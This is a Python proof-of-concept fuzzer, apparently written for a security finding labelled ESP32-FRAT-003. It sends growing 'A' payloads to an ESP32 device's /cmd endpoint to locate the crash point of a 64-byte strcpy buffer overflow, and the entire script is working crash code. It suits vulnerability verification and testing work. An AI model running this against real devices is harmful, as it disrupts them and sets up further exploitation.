#!/usr/bin/env python3
"""
fuzz_cmd_overflow.py - Fuzz ESP32-FRAT-003 (Buffer Overflow in /cmd)
Sends growing payloads to the /cmd endpoint to find the crash threshold
for the 64-byte cmdBuffer strcpy overflow.
"""

import argparse
import sys
import requests

class CmdFuzzer:
    def __init__(self, target_ip, port=80):
        self.url = f"http://{target_ip}:{port}/cmd"

    def send(self, length):
        payload = "A" * length
        try:
            r = requests.post(self.url, data={"c": payload}, timeout=3)
            print(f"[*] len={length:4d} -> HTTP {r.status_code}")
            return True
        except requests.exceptions.RequestException as e:
            print(f"[-] len={length:4d} -> no response ({e.__class__.__name__})")
            return False

    def run(self, start=8, stop=512, step=8):
        print(f"[*] Fuzzing {self.url} (cmdBuffer is 64 bytes)")
        for length in range(start, stop + 1, step):
            if not self.send(length):
                print(f"\n[+] VULNERABILITY CONFIRMED: device stopped responding at len={length}")
                print(f"[+] Expected break point: just past 63 bytes (buffer is char[64])")
                return length
        print("\n[-] Device survived up to", stop, "bytes - raise --stop to continue")
        return None

def main():
    parser = argparse.ArgumentParser(description="ESP32-FRAT-003 /cmd overflow fuzzer")
    parser.add_argument("--target", required=True, help="Target device IP address")
    parser.add_argument("--port", type=int, default=80, help="HTTP port (default: 80)")
    parser.add_argument("--start", type=int, default=8, help="Starting payload length")
    parser.add_argument("--stop", type=int, default=512, help="Max payload length")
    parser.add_argument("--step", type=int, default=8, help="Length increment")
    args = parser.parse_args()

    fuzzer = CmdFuzzer(args.target, args.port)
    crash_len = fuzzer.run(args.start, args.stop, args.step)
    sys.exit(0 if crash_len else 1)

if __name__ == "__main__":
    main()
